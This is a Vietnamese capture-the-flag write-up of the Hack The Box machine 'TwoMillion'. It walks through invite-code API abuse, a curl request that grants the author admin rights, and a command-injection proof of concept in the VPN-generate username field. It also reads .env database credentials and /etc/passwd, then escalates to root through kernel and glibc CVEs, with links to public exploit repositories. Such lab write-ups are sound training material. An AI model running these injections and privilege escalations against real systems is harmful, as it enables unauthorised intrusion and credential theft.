# Link Máy: https://app.hackthebox.com/machines/TwoMillion

# Attack Vector

- www-data: Nmap -> Web Enumeration + source code analyst -> API abuse + IDOR -> code injection -> reverse shell
- admin: env enumeration -> password -> admin creds
- root:  -> Overlays FS kernel level exploit CVE-2023-0386


# Nmap 

```bash
┌─[gerryhtb@parrot]─[~/Desktop/lab]
└──_ $nmap -sC -sV 10.129.83.115
Starting Nmap 7.95 ( https://nmap.org ) at 2026-12-26 14:57 +07
Nmap scan report for 10.129.83.115
Host is up (0.096s latency).
Not shown: 998 closed tcp ports (conn-refused)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.1 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 3e:ea:45:4b:c5:d1:6d:6f:e2:d4:d1:3b:0a:3d:a9:4f (ECDSA)
|_  256 64:cc:75:de:4a:e6:a5:b4:73:eb:3f:1b:cf:b4:e3:94 (ED25519)
80/tcp open  http    nginx
|_http-title: Did not follow redirect to http://2million.htb/
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 20.77 seconds


```

- Nhận xét về host:
  - cổng 22 chạy SSH: cho chúng ta 1 chút thông tin về máy ubuntu
  - cổng 80 chạy web server nginx với hostname 2million.htb


# Web Enumeration

Ảnh của trang web
![alt text](image.png)

trang invite 

![alt text](image-1.png)



trong đoạn code của file inviteapi.min.js có 1 đoạn mã dưới đáy bị Obfusuction 

```javascript
eval(function(p, a, c, k, e, d) {
    e = function(c) {
        return c.toString(36)
    }
    ;
    if (!''.replace(/^/, String)) {
        while (c--) {
            d[c.toString(a)] = k[c] || c.toString(a)
        }
        k = [function(e) {
            return d[e]
        }
        ];
        e = function() {
            return '\\w+'
        }
        ;
        c = 1
    }
    ;while (c--) {
        if (k[c]) {
            p = p.replace(new RegExp('\\b' + e(c) + '\\b','g'), k[c])
        }
    }
    return p
}('1 i(4){h 8={"4":4};$.9({a:"7",5:"6",g:8,b:\'/d/e/n\',c:1(0){3.2(0)},f:1(0){3.2(0)}})}1 j(){$.9({a:"7",5:"6",b:\'/d/e/k/l/m\',c:1(0){3.2(0)},f:1(0){3.2(0)}})}', 24, 24, 'response|function|log|console|code|dataType|json|POST|formData|ajax|type|url|success|api/v1|invite|error|data|var|verifyInviteCode|makeInviteCode|how|to|generate|verify'.split('|'), 0, {}))
```


Đoạn mã cuối khi được giải ra thì phát hiện được các api đáng ngờ


```javascript
function verifyInviteCode(code) {
    var formData = {
        code: code
    };

    $.ajax({
        type: "POST",
        url: "/api/v1/invite/verify",
        dataType: "json",
        data: formData,

        success: function(response) {
            console.log(response);
        },

        error: function(response) {
            console.log(response);
        }
    });
}


function makeInviteCode() {
    $.ajax({
        type: "POST",
        url: "/api/v1/invite/how/to/generate",
        dataType: "json",

        success: function(response) {
            console.log(response);
        },

        error: function(response) {
            console.log(response);
        }
    });
}
```



- Các API được phát hiện và vai trò của chúng
	-  /api/v1/invite/how/to/generate: chắc là để generate
	- /api/v1/invite/verify: để xác minh code


Thực hiện POST API /api/v1/invite/how/to/generate cho thấy kết quả trả vể 1 đoạn mã bị encrypted bằng ROT13

```bash
┌─[gerryhtb@parrot]─[~/Desktop/Home-Made-Writeup]
└──_ $curl -s http://2million.htb/api/v1/invite/how/to/generate -X POST | jq
{
  "0": 200,
  "success": 1,
  "data": {
    "data": "Va beqre gb trarengr gur vaivgr pbqr, znxr n CBFG erdhrfg gb /ncv/i1/vaivgr/trarengr",
    "enctype": "ROT13"
  },
  "hint": "Data is encrypted ... We should probbably check the encryption type in order to decrypt it..."
}
```

mã rot13 cho thấy 1 POST API nữa được phát hiện /api/v1/invite/generate giúp tạo invite code
```bash
┌─[gerryhtb@parrot]─[~/Desktop/Home-Made-Writeup]
└──_ $echo "Va beqre gb trarengr gur vaivgr pbqr, znxr n CBFG erdhrfg gb /ncv/i1/vaivgr/trarengr" | tr 'A-Za-z' 'N-ZA-Mn-za-m'

In order to generate the invite code, make a POST request to /api/v1/invite/generate
```


Tạo mã bằng cách sử dụng API trên, kết quả cho ra được xác định code bị mã hóa base64. Sau khi kết hợp việc giải mã và sử dụng API verify /api/v1/invite/verify, output đã cho ra 1 đoạn mã invite code thích hợp để tạo tài khoản truy cập web


```bash
┌─[_]─[gerryhtb@parrot]─[~/Desktop/Home-Made-Writeup]
└──_ $curl -s http://2million.htb/api/v1/invite/generate -X POST | jq
{
  "0": 200,
  "success": 1,
  "data": {
    "code": "Tlg4TEwtTU9VSzYtVFRWVlotQUxESFU=",
    "format": "encoded"
  }
}



┌─[gerryhtb@parrot]─[~/Desktop/Home-Made-Writeup]
└──_ $echo Tlg4TEwtTU9VSzYtVFRWVlotQUxESFU= | base64 -d
NX8LL-MOUK6-TTVVZ-ALDHU


┌─[gerryhtb@parrot]─[~/Desktop/Home-Made-Writeup]
└──_ $curl -s http://2million.htb/api/v1/invite/verify -X POST --data "code=NX8LL-MOUK6-TTVVZ-ALDHU" | jq
{
  "0": 200,
  "success": 1,
  "data": {
    "message": "Invite code is valid!"
  }
}

```


Ngay sau khi có session cookie, tiến hành enumerate hệ thống và xác định được các API và hướng dẫn sử dụng của API


```bash
┌─[gerryhtb@parrot]─[~/Desktop/Home-Made-Writeup]
└──_ $curl -s http://2million.htb/api/v1 -H "Cookie: PHPSESSID=45t99n4t9j23re9bbsacopmql2" | jq
{
  "v1": {
    "user": {
      "GET": {
        "/api/v1": "Route List",
        "/api/v1/invite/how/to/generate": "Instructions on invite code generation",
        "/api/v1/invite/generate": "Generate invite code",
        "/api/v1/invite/verify": "Verify invite code",
        "/api/v1/user/auth": "Check if user is authenticated",
        "/api/v1/user/vpn/generate": "Generate a new VPN configuration",
        "/api/v1/user/vpn/regenerate": "Regenerate VPN configuration",
        "/api/v1/user/vpn/download": "Download OVPN file"
      },
      "POST": {
        "/api/v1/user/register": "Register a new user",
        "/api/v1/user/login": "Login with existing user"
      }
    },
    "admin": {
      "GET": {
        "/api/v1/admin/auth": "Check if user is admin"
      },
      "POST": {
        "/api/v1/admin/vpn/generate": "Generate VPN for specific user"
      },
      "PUT": {
        "/api/v1/admin/settings/update": "Update user settings"
      }
    }
  }
}
```

Phát hiện lỗ hổng IDOR PUT trong API /api/v1/admin/settings/update có thể được lợi dụng để trao quyền admin cho bất kỳ user nào



Nâng quyền bản thân

```bash
┌─[gerryhtb@parrot]─[~/Desktop/Home-Made-Writeup]
└──_ $curl -i -s -X PUT \
  'http://2million.htb/api/v1/admin/settings/update' \
  -H 'Cookie: PHPSESSID=45t99n4t9j23re9bbsacopmql2' \
  -H 'Content-Type: application/json' \
  --data '{"email":"dongdc098@gmail.com","is_admin":1}'
HTTP/1.1 200 OK
Server: nginx
Date: Sat, 26 Dec 2026 08:30:46 GMT
Content-Type: application/json
Transfer-Encoding: chunked
Connection: keep-alive
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache

{"id":13,"username":"test","is_admin":1}




```


# shell as www-data

Để ý rằng bây giờ còn mỗi API còn lại là generate /api/v1/admin/vpn/generate chưa được sử dụng trong quá trình pentest. Thực hiện test API cho thấy API lộ ra 1 lỗ hổng code injection trên parameter username, từ đó Attacker có thể lợi dụng lỗ hổng này để chiếm được shell bằng cách thực hiện tiêm 1 đoạn mã chứa reverse shell vào parameter trên


POC:
```bash
┌─[gerryhtb@parrot]─[~/Desktop/Home-Made-Writeup]
└──_ $curl -i -s -X POST   'http://2million.htb/api/v1/admin/vpn/generate'   -H 'Cookie: PHPSESSID=45t99n4t9j23re9bbsacopmql2'   -H 'Content-Type: application/json'   --data '{"username":"abc; id #"}'
HTTP/1.1 200 OK
Server: nginx
Date: Sat, 26 Dec 2026 08:37:38 GMT
Content-Type: text/html; charset=UTF-8
Transfer-Encoding: chunked
Connection: keep-alive
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache

uid=33(www-data) gid=33(www-data) groups=33(www-data)
```


![alt text](image-2.png)



# shell as admin

Sau khi thực hiện lateral movement, trên host server có user tên là admin và đọc file .env tại /var/wwww/html cho ra credentials có thể là của admin: admin:SuperDuperPass123

```bash
www-data@2million:~/html$ ls -la
total 56
drwxr-xr-x 10 root root 4096 Dec 26 08:40 .
drwxr-xr-x  3 root root 4096 Jun  6  2023 ..
-rw-r--r--  1 root root   87 Jun  2  2023 .env
-rw-r--r--  1 root root 1237 Jun  2  2023 Database.php
-rw-r--r--  1 root root 2787 Jun  2  2023 Router.php
drwxr-xr-x  5 root root 4096 Dec 26 08:40 VPN
drwxr-xr-x  2 root root 4096 Jun  6  2023 assets
drwxr-xr-x  2 root root 4096 Jun  6  2023 controllers
drwxr-xr-x  5 root root 4096 Jun  6  2023 css
drwxr-xr-x  2 root root 4096 Jun  6  2023 fonts
drwxr-xr-x  2 root root 4096 Jun  6  2023 images
-rw-r--r--  1 root root 2692 Jun  2  2023 index.php
drwxr-xr-x  3 root root 4096 Jun  6  2023 js
drwxr-xr-x  2 root root 4096 Jun  6  2023 views
www-data@2million:~/html$ cat .env
DB_HOST=127.0.0.1
DB_DATABASE=htb_prod
DB_USERNAME=admin
DB_PASSWORD=SuperDuperPass123
www-data@2million:~/html$ cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/bin/bash
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
systemd-network:x:101:102:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin
systemd-resolve:x:102:103:systemd Resolver,,,:/run/systemd:/usr/sbin/nologin
messagebus:x:103:104::/nonexistent:/usr/sbin/nologin
systemd-timesync:x:104:105:systemd Time Synchronization,,,:/run/systemd:/usr/sbin/nologin
pollinate:x:105:1::/var/cache/pollinate:/bin/false
sshd:x:106:65534::/run/sshd:/usr/sbin/nologin
syslog:x:107:113::/home/syslog:/usr/sbin/nologin
uuidd:x:108:114::/run/uuidd:/usr/sbin/nologin
tcpdump:x:109:115::/nonexistent:/usr/sbin/nologin
tss:x:110:116:TPM software stack,,,:/var/lib/tpm:/bin/false
landscape:x:111:117::/var/lib/landscape:/usr/sbin/nologin
fwupd-refresh:x:112:118:fwupd-refresh user,,,:/run/systemd:/usr/sbin/nologin
usbmux:x:113:46:usbmux daemon,,,:/var/lib/usbmux:/usr/sbin/nologin
lxd:x:999:100::/var/snap/lxd/common/lxd:/bin/false
mysql:x:114:120:MySQL Server,,,:/nonexistent:/bin/false
admin:x:1000:1000::/home/admin:/bin/bash
memcache:x:115:121:Memcached,,,:/nonexistent:/bin/false
_laurel:x:998:998::/var/log/laurel:/bin/false
www-data@2million:~/html$
```




Login bằng SSH



```bash
┌─[_]─[gerryhtb@parrot]─[~/Desktop/lab]
└──_ $ssh admin@2million.htb
The authenticity of host '2million.htb (10.129.83.115)' can't be established.
ED25519 key fingerprint is SHA256:TgNhCKF6jUX7MG8TC01/MUj/+u0EBasUVsdSQMHdyfY.
This host key is known by the following other names/addresses:
    ~/.ssh/known_hosts:13: [hashed name]
    ~/.ssh/known_hosts:104: [hashed name]
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '2million.htb' (ED25519) to the list of known hosts.
admin@2million.htb's password:
Welcome to Ubuntu 22.04.2 LTS (GNU/Linux 5.15.70-051570-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage

  System information as of Sat Dec 26 08:47:54 AM UTC 2026

  System load:           0.0
  Usage of /:            73.1% of 4.82GB
  Memory usage:          8%
  Swap usage:            0%
  Processes:             224
  Users logged in:       0
  IPv4 address for eth0: 10.129.83.115
  IPv6 address for eth0: dead:beef::a0de:adff:fee3:44e1

 * Strictly confined Kubernetes makes edge and IoT secure. Learn how MicroK8s
   just raised the bar for easy, resilient and secure K8s cluster deployment.

   https://ubuntu.com/engage/secure-kubernetes-at-the-edge

Expanded Security Maintenance for Applications is not enabled.

0 updates can be applied immediately.

Enable ESM Apps to receive additional future security updates.
See https://ubuntu.com/esm or run: sudo pro status


The list of available updates is more than a week old.
To check for new updates run: sudo apt update

You have mail.
Last login: Tue Jun  6 12:43:11 2023 from 10.10.14.6
To run a command as administrator (user "root"), use "sudo <command>".
See "man sudo_root" for details.

```


# Shell as root

```bash
admin@2million:~$ cat /var/mail/admin
From: ch4p <ch4p@2million.htb>
To: admin <admin@2million.htb>
Cc: g0blin <g0blin@2million.htb>
Subject: Urgent: Patch System OS
Date: Tue, 1 June 2023 10:45:22 -0700
Message-ID: <9876543210@2million.htb>
X-Mailer: ThunderMail Pro 5.2

Hey admin,

I'm know you're working as fast as you can to do the DB migration. While we're partially down, can you also upgrade the OS on our web host? There have been a few serious Linux kernel CVEs already this year. That one in OverlayFS / FUSE looks nasty. We can't get popped by that.

HTB Godfather
```


đọc mail admin cho thấy server đang bị lỗ hổng OverlayFS CVE-2023-0386: Đây là Một lỗ hổng đã được phát hiện trong nhân Linux (Linux kernel), cụ thể là trong hệ thống con OverlayFS, liên quan đến việc truy cập trái phép vào quá trình thực thi các tệp tin có thiết lập quyền đặc biệt (setuid file) đi kèm với các khả năng (capabilities). Lỗ hổng này phát sinh khi người dùng sao chép một tệp tin có chứa các quyền đặc biệt từ một điểm gắn (mount point) được cấu hình là "nosuid" sang một điểm gắn khác. Lỗi ánh xạ định danh người dùng (UID mapping) này cho phép một người dùng cục bộ leo thang đặc quyền trên hệ thống.




POC:
![alt text](image-3.png)



# Unintended Path:


```bash
www-data@2million:~/html$ ldd --version
ldd (Ubuntu GLIBC 2.35-0ubuntu3.1) 2.35
Copyright (C) 2022 Free Software Foundation, Inc.
This is free software; see the source for copying conditions.  There is NO
warranty; not even for MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.
Written by Roland McGrath and Ulrich Drepper.
www-data@2million:~/html$

```


Có thê thấy host đang sử dụng thư viện GLIBC 2.35, Kết quả tìm kiếm trang web cho thấy machine có thể bị khai thác dựa trên lỗ hổng CVE-2023-4911 Looney Tunables


![alt text](image-4.png)


# POC được sử dụng


https://github.com/puckiestyle/CVE-2023-0386



https://github.com/NishanthAnand21/CVE-2023-4911-PoC